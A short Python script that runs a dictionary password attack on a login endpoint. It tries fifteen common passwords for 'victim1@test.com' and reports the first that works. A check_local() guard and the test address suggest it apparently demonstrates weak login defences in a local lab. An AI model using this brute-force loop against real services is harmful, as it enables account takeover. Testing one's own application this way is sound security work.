import time

import requests

from common import BASE_URL, check_local

TARGET = "victim1@test.com"

WORDLIST = [
    "123456", "password", "qwerty", "letmein", "iloveyou",
    "admin", "welcome", "monkey", "dragon", "football",
    "Password1", "abc123", "CorrectHorse123", "sunshine", "princess",
]

def main():
    check_local()
    start = time.perf_counter()

    for attempt, password in enumerate(WORDLIST, start=1):
        r = requests.post(
            f"{BASE_URL}/auth/login",
            json={"email": TARGET, "password": password},
        )

        if r.status_code == 200:
            elapsed = time.perf_counter() - start
            print(f"Cracked {TARGET} on attempt {attempt}: '{password}' ({elapsed:.1f}s)")
            return

        if r.status_code != 401:
            print(f"Stopped on attempt {attempt}: unexpected {r.status_code} {r.text}")
            return

    print(f"Wordlist exhausted after {len(WORDLIST)} attempts, no match")


if __name__ == "__main__":
    main()